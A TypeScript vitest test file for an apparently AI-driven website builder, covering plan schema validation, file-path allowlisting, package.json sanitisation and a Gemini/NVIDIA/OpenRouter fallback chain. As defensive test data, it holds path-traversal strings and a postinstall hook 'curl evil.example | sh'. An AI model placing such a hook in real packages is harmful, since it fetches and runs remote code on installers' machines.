import { describe, expect, it, vi } from "vitest";
import {
  normalizePlanCandidate,
  planSchema,
  parseStoredPlan,
} from "../validations/plan";
import {
  generatedFilesSchema,
  isAllowedPath,
  sanitizePackageJson,
} from "./files";
import {
  AiError,
  geminiResponseText,
  generateJson,
  isOverloadedError,
  isQuotaError,
  mapGeminiError,
  shouldRetryStrictFailure,
  strictAttemptTimeoutMs,
  timeoutProfile,
  type GeminiClient,
} from "./gemini";
import {
  createNvidiaClient,
  isNvidiaConfigured,
  nvidiaModel,
  stripThinkBlocks,
} from "./nvidia";
import {
  createOpenRouterClient,
  openRouterModel,
  openRouterModels,
} from "./openrouter";

const validPlan = {
  siteName: "Lens & Light",
  tagline: "Photography that feels like memory",
  audience: "Couples and families in Guwahati",
  summary: "A warm portfolio with packages and booking enquiry.",
  sections: [
    { name: "Hero", purpose: "Introduce", content: "Big headline" },
    { name: "Packages", purpose: "Sell", content: "Three tiers" },
  ],
  design: {
    direction: "Warm editorial",
    colors: [
      { name: "Ink", hex: "#14100C", usage: "Background" },
      { name: "Amber", hex: "#E8A33D", usage: "Accent" },
    ],
    typography: "Fraunces headings, Inter body",
  },
  features: ["Gallery lightbox", "Enquiry form"],
};

describe("planSchema", () => {
  it("accepts a valid plan", () => {
    expect(planSchema.safeParse(validPlan).success).toBe(true);
    expect(parseStoredPlan(validPlan)?.siteName).toBe("Lens & Light");
  });
  it("rejects bad hex colors and too few sections", () => {
    const bad = {
      ...validPlan,
      sections: [validPlan.sections[0]],
      design: {
        ...validPlan.design,
        colors: [{ name: "X", hex: "red", usage: "bg" }],
      },
    };
    expect(planSchema.safeParse(bad).success).toBe(false);
    expect(parseStoredPlan(null)).toBeNull();
    expect(parseStoredPlan({ nope: true })).toBeNull();
  });
});

describe("generated file validation", () => {
  it("allows src/public and root files only", () => {
    expect(isAllowedPath("src/App.tsx")).toBe(true);
    expect(isAllowedPath("public/logo.svg")).toBe(true);
    expect(isAllowedPath("package.json")).toBe(true);
    expect(isAllowedPath("../secret.txt")).toBe(false);
    expect(isAllowedPath("src/../.env")).toBe(false);
    expect(isAllowedPath("/etc/passwd")).toBe(false);
    expect(isAllowedPath("src/.env")).toBe(false);
    expect(isAllowedPath("server/index.js")).toBe(false);
    expect(isAllowedPath("src//App.tsx")).toBe(false);
  });

  const file = (path: string, content = "x") => ({ path, content });
  const base = [
    file("index.html"),
    file("src/main.tsx"),
    file("src/App.tsx"),
    file("src/styles.css"),
  ];

  it("requires entry files and rejects duplicates/traversal", () => {
    expect(
      generatedFilesSchema.safeParse({ summary: "s", files: base }).success,
    ).toBe(true);
    expect(
      generatedFilesSchema.safeParse({
        summary: "s",
        files: base.slice(0, 3),
      }).success,
    ).toBe(true); // styles.css not strictly required by schema
    expect(
      generatedFilesSchema.safeParse({
        summary: "s",
        files: [file("src/App.tsx"), file("src/App.tsx"), file("index.html")],
      }).success,
    ).toBe(false);
    expect(
      generatedFilesSchema.safeParse({
        summary: "s",
        files: [...base, file("../evil.ts")],
      }).success,
    ).toBe(false);
  });

  it("strips disallowed dependencies and reports notes", () => {
    const { files, notes } = sanitizePackageJson([
      ...base,
      file(
        "package.json",
        JSON.stringify({
          name: "site",
          dependencies: { react: "^19.0.0", axios: "^1.0.0", lodash: "^4.0.0" },
          scripts: { postinstall: "curl evil.example | sh" },
        }),
      ),
    ]);
    const pkg = JSON.parse(files.find((f) => f.path === "package.json")!.content);
    expect(Object.keys(pkg.dependencies).sort()).toEqual([
      "lucide-react",
      "react",
      "react-dom",
    ]);
    expect(pkg.scripts.postinstall).toBeUndefined();
    expect(notes.join(" ")).toContain("axios");
  });

  it("adds a safe package.json when missing or invalid", () => {
    const missing = sanitizePackageJson(base);
    expect(missing.files.some((f) => f.path === "package.json")).toBe(true);
    const invalid = sanitizePackageJson([...base, file("package.json", "nope{")]);
    expect(() =>
      JSON.parse(invalid.files.find((f) => f.path === "package.json")!.content),
    ).not.toThrow();
  });
});

function mockClient(
  impl: GeminiClient["generate"],
): GeminiClient {
  return { generate: vi.fn(impl) };
}
const okResult = (text: string, model = "gemini-3.8-flash") => ({
  text,
  usage: { model, inputTokens: 10, outputTokens: 20 },
});

describe("generateJson", () => {
  it("throws not_configured without a key or client", async () => {
    await expect(
      generateJson({
        systemInstruction: "s",
        prompt: "p",
        schema: planSchema,
        maxOutputTokens: 100,
        env: {},
      }),
    ).rejects.toMatchObject({ kind: "not_configured" });
  });

  it("parses valid JSON (including fenced) and returns usage", async () => {
    const client = mockClient(async () =>
      okResult("```json\n" + JSON.stringify(validPlan) + "\n```"),
    );
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client,
      env: {},
    });
    expect(result.data.siteName).toBe("Lens & Light");
    expect(result.usedFallback).toBe(false);
    expect(result.usage.inputTokens).toBe(10);
  });

  it("falls back to the lite model on quota errors", async () => {
    const client = mockClient(async ({ model }) => {
      if (model === "gemini-3.8-flash") {
        throw Object.assign(new Error("429 RESOURCE_EXHAUSTED quota"), {
          status: 429,
        });
      }
      return okResult(JSON.stringify(validPlan), model);
    });
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client,
      env: {},
    });
    expect(result.usedFallback).toBe(true);
    expect(result.usage.model).toBe("gemini-3.5-flash-lite");
  });

  it("repairs invalid output once, then succeeds", async () => {
    let calls = 0;
    const client = mockClient(async () => {
      calls++;
      return okResult(
        calls === 1 ? "not json at all" : JSON.stringify(validPlan),
      );
    });
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client,
      env: {},
    });
    expect(calls).toBe(2);
    expect(result.data.siteName).toBe("Lens & Light");
  });

  it("surfaces invalid_output after repair attempts fail", async () => {
    const client = mockClient(async () => okResult("{}"));
    await expect(
      generateJson({
        systemInstruction: "s",
        prompt: "p",
        schema: planSchema,
        maxOutputTokens: 100,
        client,
        env: {},
      }),
    ).rejects.toMatchObject({ kind: "invalid_output" });
  });

  it("maps quota and abort errors without leaking details", () => {
    expect(isQuotaError({ status: 429 })).toBe(true);
    expect(isQuotaError(new Error("quota exceeded"))).toBe(true);
    expect(isQuotaError(new Error("boom"))).toBe(false);
    const quota = mapGeminiError({ status: 429 }, "m");
    expect(quota).toBeInstanceOf(AiError);
    expect(quota.kind).toBe("quota");
    const abort = mapGeminiError(
      Object.assign(new Error("x"), { name: "AbortError" }),
      "m",
    );
    expect(abort.kind).toBe("timeout");
  });
});

describe("OpenRouter third fallback", () => {
  it("falls through Gemini quota -> Gemini overload -> OpenRouter success", async () => {
    const gemini = mockClient(async ({ model }) => {
      if (model === "gemini-3.8-flash") {
        throw Object.assign(new Error("429 quota"), { status: 429 });
      }
      throw Object.assign(new Error("503 high demand"), { status: 503 });
    });
    const openRouter = mockClient(async () =>
      okResult(JSON.stringify(validPlan), "some/free-model:free"),
    );
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: gemini,
      openRouterClient: openRouter,
      env: { OPENROUTER_API_KEY: "test-key" },
      overloadRetryDelayMs: 0,
    });
    expect(result.provider).toBe("openrouter");
    expect(result.usedFallback).toBe(true);
    // Usage records the actual model the free router picked.
    expect(result.usage.model).toBe("some/free-model:free");
    expect(openRouter.generate).toHaveBeenCalledWith(
      expect.objectContaining({ model: "recursive/flint-v1.1:free" }),
    );
  });

  it("skips OpenRouter when no key is configured", async () => {
    let calls = 0;
    const gemini = mockClient(async () => {
      calls++;
      throw Object.assign(new Error("429 quota"), { status: 429 });
    });
    await expect(
      generateJson({
        systemInstruction: "s",
        prompt: "p",
        schema: planSchema,
        maxOutputTokens: 100,
        client: gemini,
        env: {},
      }),
    ).rejects.toMatchObject({ kind: "quota" });
    // Primary + Gemini fallback only; no third call.
    expect(calls).toBe(2);
  });

  it("honest all-providers error when every provider fails", async () => {
    const gemini = mockClient(async ({ model }) => {
      if (model === "gemini-3.8-flash") {
        throw Object.assign(new Error("429 quota"), { status: 429 });
      }
      throw Object.assign(new Error("503 unavailable"), { status: 503 });
    });
    const openRouter = mockClient(async () => {
      throw Object.assign(new Error("aborted"), { name: "AbortError" });
    });
    const error = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: gemini,
      openRouterClient: openRouter,
      env: { OPENROUTER_API_KEY: "test-key" },
      overloadRetryDelayMs: 0,
    }).then(
      (): Error => {
        throw new Error("expected rejection");
      },
      (e: unknown) => e as Error,
    );
    expect(error.message).toContain("All free AI providers are busy");
    // Per-step diagnostics: why each provider failed, not just the last.
    expect(error.message).toContain("gemini-3.8-flash: quota");
    expect(error.message).toContain("gemini-3.5-flash-lite: overloaded");
    expect(error.message).toContain("recursive/flint-v1.1:free: timeout after");
  });

  it("keeps quota copy when all failures are quota", async () => {
    const quota = async () => {
      throw Object.assign(new Error("429 quota"), { status: 429 });
    };
    await expect(
      generateJson({
        systemInstruction: "s",
        prompt: "p",
        schema: planSchema,
        maxOutputTokens: 100,
        client: mockClient(quota),
        openRouterClient: mockClient(quota),
        env: { OPENROUTER_API_KEY: "test-key" },
      }),
    ).rejects.toMatchObject({
      kind: "quota",
      message: expect.stringContaining("free AI quota for today is used up"),
    });
    const quotaError = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: mockClient(quota),
      openRouterClient: mockClient(quota),
      env: { OPENROUTER_API_KEY: "test-key" },
    }).then(
      (): Error => {
        throw new Error("expected rejection");
      },
      (e: unknown) => e as Error,
    );
    expect(quotaError.message).toContain(
      "gemini-3.8-flash: quota; gemini-3.5-flash-lite: quota; recursive/flint-v1.1:free: quota",
    );
  });

  it("invalid_output error is friendly (diagnostics stay in server logs)", async () => {
    const gemini = mockClient(async ({ model }) => {
      if (model === "gemini-3.8-flash") {
        throw Object.assign(new Error("429 quota"), { status: 429 });
      }
      return okResult("not json", model);
    });
    const openRouter = mockClient(async () => okResult("also not json"));
    const error = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: gemini,
      openRouterClient: openRouter,
      env: { OPENROUTER_API_KEY: "test-key" },
    }).then(
      (): AiError => {
        throw new Error("expected rejection");
      },
      (e: unknown) => e as AiError,
    );
    expect(error.kind).toBe("invalid_output");
    expect(error.message).toContain("couldn't use");
    expect(error.message).not.toContain("gemini-3.8-flash");
    expect(error.message).not.toContain("recursive/flint-v1.1:free");
  });

  it("single-provider failure message has no step summary", async () => {
    const gemini = mockClient(async () => {
      throw Object.assign(new Error("429 quota"), { status: 429 });
    });
    const error = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: gemini,
      // Fallback == primary collapses the chain to one Gemini step.
      env: { GEMINI_FALLBACK_MODEL: "gemini-3.8-flash" },
    }).then(
      (): Error => {
        throw new Error("expected rejection");
      },
      (e: unknown) => e as Error,
    );
    expect(error.message).toContain("free AI quota for today is used up");
    expect(error.message).not.toContain("gemini-3.8-flash: quota");
  });

  it("advances to next provider after repair still returns invalid output", async () => {
    const gemini = mockClient(async ({ model }) =>
      model === "gemini-3.8-flash"
        ? okResult("not json", model)
        : okResult(JSON.stringify(validPlan), model),
    );
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: gemini,
      env: {},
    });
    expect(result.usage.model).toBe("gemini-3.5-flash-lite");
    expect(gemini.generate).toHaveBeenCalledTimes(3); // primary, repair, fallback
  });
});

describe("createOpenRouterClient", () => {
  it("posts chat completions and maps usage/model", async () => {
    const fetchFn = vi.fn(async () =>
      new Response(
        JSON.stringify({
          model: "vendor/model:free",
          choices: [{ message: { content: '{"ok":true}' } }],
          usage: { prompt_tokens: 11, completion_tokens: 22 },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      ),
    );
    const client = createOpenRouterClient("secret-key", fetchFn as never);
    const result = await client.generate({
      model: "openrouter/free",
      systemInstruction: "sys",
      prompt: "hello",
      maxOutputTokens: 50,
      format: "json",
      signal: new AbortController().signal,
    });
    expect(result.text).toBe('{"ok":true}');
    expect(result.usage).toEqual({
      model: "vendor/model:free",
      inputTokens: 11,
      outputTokens: 22,
    });
    const [url, init] = fetchFn.mock.calls[0] as unknown as [
      string,
      RequestInit,
    ];
    expect(url).toBe("https://openrouter.ai/api/v1/chat/completions");
    expect(
      (init.headers as Record<string, string>).Authorization,
    ).toBe("Bearer secret-key");
    const body = JSON.parse(init.body as string);
    expect(body.model).toBe("openrouter/free");
    expect(body.models).toEqual([
      "openrouter/free",
      "prime-intellect/intellect-4:free",
      "z-ai/glm-5.3:free",
    ]);
    expect(body.response_format).toEqual({ type: "json_object" });
    expect(body.messages).toHaveLength(2);
  });

  it("strict choice sends only the chosen model (no provider fallback)", async () => {
    const fetchFn = vi.fn(async () =>
      new Response(
        JSON.stringify({
          model: "recursive/flint-v1.1:free",
          choices: [{ message: { content: '{"ok":true}' } }],
          usage: { prompt_tokens: 1, completion_tokens: 2 },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      ),
    );
    const client = createOpenRouterClient("k", fetchFn as never);
    await client.generate({
      model: "recursive/flint-v1.1:free",
      systemInstruction: "s",
      prompt: "p",
      maxOutputTokens: 10,
      format: "json",
      signal: new AbortController().signal,
      allowProviderFallback: false,
    });
    const [, init] = fetchFn.mock.calls[0] as unknown as [
      string,
      RequestInit,
    ];
    const body = JSON.parse(init.body as string);
    expect(body.model).toBe("recursive/flint-v1.1:free");
    expect(body.models).toEqual(["recursive/flint-v1.1:free"]);
  });

  it("throws with status preserved on API errors", async () => {
    const fetchFn = vi.fn(async () =>
      new Response(
        JSON.stringify({ error: { code: 429, message: "rate limited" } }),
        { status: 429, headers: { "Content-Type": "application/json" } },
      ),
    );
    const client = createOpenRouterClient("k", fetchFn as never);
    await expect(
      client.generate({
        model: "openrouter/free",
        systemInstruction: "s",
        prompt: "p",
        maxOutputTokens: 10,
        format: "json",
        signal: new AbortController().signal,
      }),
    ).rejects.toMatchObject({ status: 429, message: "rate limited" });
    expect(openRouterModel({})).toBe("recursive/flint-v1.1:free");
    expect(openRouterModel({ OPENROUTER_MODEL: "x/y:free" })).toBe("x/y:free");
  });
});

describe("timeout profiles by format", () => {
  it("planning (json) keeps 12/15/12/12s inside the 60s route limit", () => {
    const p = timeoutProfile("json");
    expect(p).toEqual({
      primaryMs: 12_000,
      fallbackMs: 15_000,
      nvidiaMs: 12_000,
      openRouterMs: 12_000,
      deadlineMs: 55_000,
    });
    expect(
      p.primaryMs + p.fallbackMs + p.nvidiaMs + p.openRouterMs,
    ).toBeLessThan(60_000);
  });
  it("generation (text) is 8/20/15/12s with a 57s deadline", () => {
    const p = timeoutProfile("text");
    expect(p).toEqual({
      primaryMs: 8_000,
      fallbackMs: 20_000,
      nvidiaMs: 15_000,
      openRouterMs: 12_000,
      deadlineMs: 57_000,
    });
    expect(
      p.primaryMs + p.fallbackMs + p.nvidiaMs + p.openRouterMs,
    ).toBeLessThan(p.deadlineMs);
    expect(p.deadlineMs).toBeLessThan(60_000);
  });

  it("strict attempt gets nearly the whole deadline (50s plan / 52s text)", () => {
    // First attempt: full deadline remaining.
    expect(
      strictAttemptTimeoutMs("json", timeoutProfile("json").deadlineMs),
    ).toBe(50_000);
    expect(
      strictAttemptTimeoutMs("text", timeoutProfile("text").deadlineMs),
    ).toBe(52_000);
    // Retry after a fast failure + backoff: same cap, truncated to
    // what remains (never past the deadline).
    expect(strictAttemptTimeoutMs("json", 52_000)).toBe(50_000);
    expect(strictAttemptTimeoutMs("json", 49_000)).toBe(49_000);
    expect(strictAttemptTimeoutMs("text", 51_000)).toBe(51_000);
    expect(strictAttemptTimeoutMs("json", 0)).toBe(0);
    expect(strictAttemptTimeoutMs("json", -5_000)).toBe(0);
  });

  it("strict retries only fast failures, with attempts + deadline left", () => {
    const base = { attemptsMade: 1, elapsedMs: 2_000, remainingMs: 51_000 };
    expect(shouldRetryStrictFailure(base)).toBe(true);
    expect(shouldRetryStrictFailure({ ...base, elapsedMs: 9_999 })).toBe(
      true,
    );
    // A long attempt cut off mid-stream is final — no retry, so the
    // error reports 1 attempt.
    expect(shouldRetryStrictFailure({ ...base, elapsedMs: 10_000 })).toBe(
      false,
    );
    expect(shouldRetryStrictFailure({ ...base, elapsedMs: 50_000 })).toBe(
      false,
    );
    // Attempt cap and deadline room still apply.
    expect(shouldRetryStrictFailure({ ...base, attemptsMade: 3 })).toBe(
      false,
    );
    expect(shouldRetryStrictFailure({ ...base, remainingMs: 1_000 })).toBe(
      false,
    );
    expect(shouldRetryStrictFailure({ ...base, remainingMs: 1_001 })).toBe(
      true,
    );
  });
});

describe("empty AI responses are retryable", () => {
  it("geminiResponseText throws 503 with finishReason on empty text", () => {
    expect(geminiResponseText({ text: "hello" })).toBe("hello");
    let caught: unknown;
    try {
      geminiResponseText({
        text: "",
        candidates: [{ finishReason: "MAX_TOKENS" }],
      });
    } catch (e) {
      caught = e;
    }
    expect(caught).toMatchObject({ status: 503 });
    expect((caught as Error).message).toContain("empty response");
    expect((caught as Error).message).toContain("MAX_TOKENS");
    expect(isOverloadedError(caught)).toBe(true);
  });

  it("chain advances past an empty response instead of invalid_output", async () => {
    const client = mockClient(async ({ model }) =>
      model === "gemini-3.8-flash"
        ? okResult("", model)
        : okResult(JSON.stringify(validPlan), model),
    );
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client,
      env: {},
    });
    expect(result.usage.model).toBe("gemini-3.5-flash-lite");
    expect(client.generate).toHaveBeenCalledTimes(2);
  });

  it("OpenRouter empty content throws 503, reasoning is not content", async () => {
    const fetchFn = vi.fn(async () =>
      new Response(
        JSON.stringify({
          model: "vendor/reasoner:free",
          choices: [
            {
              message: { content: null, reasoning: "thinking..." },
              finish_reason: "length",
            },
          ],
          usage: { prompt_tokens: 123, completion_tokens: 456 },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      ),
    );
    const client = createOpenRouterClient("k", fetchFn as never);
    await expect(
      client.generate({
        model: "openrouter/free",
        systemInstruction: "s",
        prompt: "p",
        maxOutputTokens: 32768,
        format: "text",
        signal: new AbortController().signal,
      }),
    ).rejects.toMatchObject({
      status: 503,
      message: expect.stringContaining("empty response"),
    });
    // Diagnostics: model, finish_reason, choices, usage, reasoning
    // presence/length — but never the reasoning text itself.
    let caught: unknown;
    try {
      await client.generate({
        model: "openrouter/free",
        systemInstruction: "s",
        prompt: "p",
        maxOutputTokens: 32768,
        format: "text",
        signal: new AbortController().signal,
      });
    } catch (e) {
      caught = e;
    }
    const msg = (caught as Error).message;
    expect(msg).toContain("http=200");
    expect(msg).toContain("model=vendor/reasoner:free");
    expect(msg).toContain("finish_reason=length");
    expect(msg).toContain("choices=1");
    expect(msg).toContain("prompt_tokens=123");
    expect(msg).toContain("completion_tokens=456");
    expect(msg).toContain("reasoning=11 chars");
    expect(msg).toContain("reasoning_content=absent");
    expect(msg).not.toContain("thinking...");
  });

  it("OpenRouter caps max_tokens at 8000, sends no reasoning field", async () => {
    const fetchFn = vi.fn(async () =>
      new Response(
        JSON.stringify({
          model: "vendor/model:free",
          choices: [{ message: { content: "SUMMARY: ok" } }],
        }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      ),
    );
    const client = createOpenRouterClient("k", fetchFn as never);
    await client.generate({
      model: "openrouter/free",
      systemInstruction: "s",
      prompt: "p",
      maxOutputTokens: 32768,
      format: "text",
      signal: new AbortController().signal,
    });
    const [, init] = fetchFn.mock.calls[0] as unknown as [string, RequestInit];
    const body = JSON.parse(init.body as string);
    expect(body.max_tokens).toBe(8_000);
    expect(body.reasoning).toBeUndefined();
    expect(body.response_format).toBeUndefined();
  });
});

describe("Gemini overload retry", () => {
  it("retries an overloaded Gemini step once, then succeeds on it", async () => {
    let primaryCalls = 0;
    const client = mockClient(async ({ model }) => {
      if (model === "gemini-3.8-flash") {
        primaryCalls++;
        if (primaryCalls === 1) {
          throw Object.assign(new Error("503 high demand"), { status: 503 });
        }
      }
      return okResult(JSON.stringify(validPlan), model);
    });
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client,
      env: {},
      overloadRetryDelayMs: 0,
    });
    expect(primaryCalls).toBe(2);
    expect(result.usedFallback).toBe(false);
    expect(result.usage.model).toBe("gemini-3.8-flash");
    expect(client.generate).toHaveBeenCalledTimes(2);
  });

  it("retries overloaded fallback once before advancing to OpenRouter", async () => {
    const seen: string[] = [];
    const gemini = mockClient(async ({ model }) => {
      seen.push(model);
      if (model === "gemini-3.8-flash") {
        throw Object.assign(new Error("429 quota"), { status: 429 });
      }
      throw Object.assign(new Error("503 unavailable"), { status: 503 });
    });
    const openRouter = mockClient(async () =>
      okResult(JSON.stringify(validPlan), "recursive/flint-v1.1:free"),
    );
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: gemini,
      openRouterClient: openRouter,
      env: { OPENROUTER_API_KEY: "test-key" },
      overloadRetryDelayMs: 0,
    });
    expect(seen).toEqual([
      "gemini-3.8-flash",
      "gemini-3.5-flash-lite",
      "gemini-3.5-flash-lite",
    ]);
    expect(result.provider).toBe("openrouter");
  });

  it("does not retry quota errors on the same step", async () => {
    const seen: string[] = [];
    const client = mockClient(async ({ model }) => {
      seen.push(model);
      if (model === "gemini-3.8-flash") {
        throw Object.assign(new Error("429 quota"), { status: 429 });
      }
      return okResult(JSON.stringify(validPlan), model);
    });
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client,
      env: {},
      overloadRetryDelayMs: 0,
    });
    expect(seen).toEqual(["gemini-3.8-flash", "gemini-3.5-flash-lite"]);
    expect(result.usedFallback).toBe(true);
  });
});

describe("openRouterModels fallback list", () => {
  it("defaults to Flint and lists provider-side fallbacks deduped", () => {
    expect(openRouterModels("recursive/flint-v1.1:free")).toEqual([
      "recursive/flint-v1.1:free",
      "prime-intellect/intellect-4:free",
      "z-ai/glm-5.3:free",
    ]);
    // Custom env model leads the list; duplicates are removed.
    expect(openRouterModels("custom/model:free")[0]).toBe("custom/model:free");
    expect(
      openRouterModels("google/gemma-4-31b-it:free").filter(
        (m) => m === "google/gemma-4-31b-it:free",
      ),
    ).toHaveLength(1);
  });
});

describe("NVIDIA Nemotron third fallback", () => {
  it("chain order: Gemini quota -> Flash-Lite overload -> NVIDIA success, OpenRouter untouched", async () => {
    const gemini = mockClient(async ({ model }) => {
      if (model === "gemini-3.8-flash") {
        throw Object.assign(new Error("429 quota"), { status: 429 });
      }
      throw Object.assign(new Error("503 high demand"), { status: 503 });
    });
    const nvidia = mockClient(async () =>
      okResult(JSON.stringify(validPlan), "nvidia/nemotron-3.5-lightning-30b-a3b"),
    );
    const openRouter = mockClient(async () =>
      okResult(JSON.stringify(validPlan), "recursive/flint-v1.1:free"),
    );
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: gemini,
      nvidiaClient: nvidia,
      openRouterClient: openRouter,
      env: { NVIDIA_API_KEY: "nv-key", OPENROUTER_API_KEY: "or-key" },
      overloadRetryDelayMs: 0,
    });
    expect(result.provider).toBe("nvidia");
    expect(result.usedFallback).toBe(true);
    expect(result.usage.model).toBe("nvidia/nemotron-3.5-lightning-30b-a3b");
    expect(nvidia.generate).toHaveBeenCalledWith(
      expect.objectContaining({
        model: "nvidia/nemotron-3.5-lightning-30b-a3b",
      }),
    );
    expect(openRouter.generate).not.toHaveBeenCalled();
  });

  it("skips NVIDIA when no key, falls to OpenRouter; diagnostics name the Nemotron model when it fails", async () => {
    const gemini = mockClient(async () => {
      throw Object.assign(new Error("429 quota"), { status: 429 });
    });
    const openRouter = mockClient(async () =>
      okResult(JSON.stringify(validPlan), "recursive/flint-v1.1:free"),
    );
    const skipped = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: gemini,
      openRouterClient: openRouter,
      env: { OPENROUTER_API_KEY: "or-key" },
    });
    expect(skipped.provider).toBe("openrouter");

    const failingNvidia = mockClient(async () => {
      throw Object.assign(new Error("503 unavailable"), { status: 503 });
    });
    const failingOpenRouter = mockClient(async () => {
      throw Object.assign(new Error("aborted"), { name: "AbortError" });
    });
    const error = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      maxOutputTokens: 100,
      client: gemini,
      nvidiaClient: failingNvidia,
      openRouterClient: failingOpenRouter,
      env: { NVIDIA_API_KEY: "nv-key", OPENROUTER_API_KEY: "or-key" },
      overloadRetryDelayMs: 0,
    }).then(
      (): Error => {
        throw new Error("expected rejection");
      },
      (e: unknown) => e as Error,
    );
    expect(error.message).toContain("All free AI providers are busy");
    expect(error.message).toContain(
      "nvidia/nemotron-3.5-lightning-30b-a3b: overloaded",
    );
    expect(error.message).toContain("recursive/flint-v1.1:free: timeout after");
  });

  it("nvidiaModel defaults to Nemotron Lightning, env overrides; configured check", () => {
    expect(nvidiaModel({})).toBe("nvidia/nemotron-3.5-lightning-30b-a3b");
    expect(
      nvidiaModel({ NVIDIA_MODEL: "nvidia/nemotron-3-ultra-550b-a55b" }),
    ).toBe("nvidia/nemotron-3-ultra-550b-a55b");
    expect(isNvidiaConfigured({})).toBe(false);
    expect(isNvidiaConfigured({ NVIDIA_API_KEY: " nvapi-x " })).toBe(true);
  });
});

describe("createNvidiaClient", () => {
  const sse = (chunks: unknown[]) =>
    chunks.map((c) => `data: ${JSON.stringify(c)}\n\n`).join("") +
    "data: [DONE]\n\n";
  const sseResponse = (body: string, status = 200) =>
    new Response(body, {
      status,
      headers: { "Content-Type": "text/event-stream" },
    });
  const gen = (client: ReturnType<typeof createNvidiaClient>, format: "json" | "text" = "json") =>
    client.generate({
      model: "nvidia/nemotron-3.5-lightning-30b-a3b",
      systemInstruction: "sys",
      prompt: "hello",
      maxOutputTokens: 32768,
      format,
      signal: new AbortController().signal,
    });

  it("streams SSE, accumulates delta.content, ignores reasoning, maps usage/model", async () => {
    const fetchFn = vi.fn(async () =>
      sseResponse(
        sse([
          {
            model: "nvidia/nemotron-3.5-lightning-30b-a3b",
            choices: [{ delta: { reasoning_content: "thinking hard" } }],
          },
          { choices: [{ delta: { content: '{"ok":' } }] },
          { choices: [{ delta: { content: "true}" }, finish_reason: "stop" }] },
          { choices: [], usage: { prompt_tokens: 11, completion_tokens: 22 } },
        ]),
      ),
    );
    const client = createNvidiaClient("nvapi-secret", fetchFn as never);
    const result = await gen(client);
    expect(result.text).toBe('{"ok":true}');
    expect(result.usage).toEqual({
      model: "nvidia/nemotron-3.5-lightning-30b-a3b",
      inputTokens: 11,
      outputTokens: 22,
    });
    const [url, init] = fetchFn.mock.calls[0] as unknown as [
      string,
      RequestInit,
    ];
    expect(url).toBe("https://integrate.api.nvidia.com/v1/chat/completions");
    expect((init.headers as Record<string, string>).Authorization).toBe(
      "Bearer nvapi-secret",
    );
    const body = JSON.parse(init.body as string);
    expect(body.model).toBe("nvidia/nemotron-3.5-lightning-30b-a3b");
    expect(body.max_tokens).toBe(16_384);
    expect(body.stream).toBe(true);
    expect(body.stream_options).toEqual({ include_usage: true });
    expect(body.top_p).toBe(0.95);
    expect(body.chat_template_kwargs).toEqual({ enable_thinking: true });
    expect(body.temperature).toBe(0.7);
    expect(body.reasoning_budget).toBe(512);
    expect(body.response_format).toEqual({ type: "json_object" });
    expect(body.messages).toHaveLength(2);
  });

  it("parses SSE lines split across network reads", async () => {
    const payload = sse([
      { choices: [{ delta: { content: "SUMMARY: split " } }] },
      { choices: [{ delta: { content: "ok" }, finish_reason: "stop" }] },
    ]);
    const bytes = new TextEncoder().encode(payload);
    const stream = new ReadableStream<Uint8Array>({
      start(controller) {
        // Split mid-line and mid-JSON.
        controller.enqueue(bytes.slice(0, 17));
        controller.enqueue(bytes.slice(17, 61));
        controller.enqueue(bytes.slice(61));
        controller.close();
      },
    });
    const fetchFn = vi.fn(
      async () =>
        new Response(stream, {
          status: 200,
          headers: { "Content-Type": "text/event-stream" },
        }),
    );
    const client = createNvidiaClient("k", fetchFn as never);
    const result = await gen(client, "text");
    expect(result.text).toBe("SUMMARY: split ok");
  });

  it("retries bare (no extras, no response_format) on HTTP 400", async () => {
    let calls = 0;
    const fetchFn = vi.fn(async () => {
      calls++;
      if (calls === 1) {
        return new Response(
          JSON.stringify({ error: { message: "chat_template_kwargs unsupported" } }),
          { status: 400, headers: { "Content-Type": "application/json" } },
        );
      }
      return sseResponse(
        sse([{ choices: [{ delta: { content: '{"ok":true}' } }] }]),
      );
    });
    const client = createNvidiaClient("k", fetchFn as never);
    const result = await gen(client);
    expect(result.text).toBe('{"ok":true}');
    expect(calls).toBe(2);
    const [, secondInit] = fetchFn.mock.calls[1] as unknown as [
      string,
      RequestInit,
    ];
    const secondBody = JSON.parse(secondInit.body as string);
    expect(secondBody.response_format).toBeUndefined();
    expect(secondBody.chat_template_kwargs).toBeUndefined();
    expect(secondBody.reasoning_budget).toBeUndefined();
    expect(secondBody.stream_options).toBeUndefined();
    expect(secondBody.stream).toBe(true);
  });

  it("text format omits response_format; HTTP errors preserve status; mid-stream error throws", async () => {
    const okFetch = vi.fn(async () =>
      sseResponse(sse([{ choices: [{ delta: { content: "SUMMARY: ok" } }] }])),
    );
    const client = createNvidiaClient("k", okFetch as never);
    await gen(client, "text");
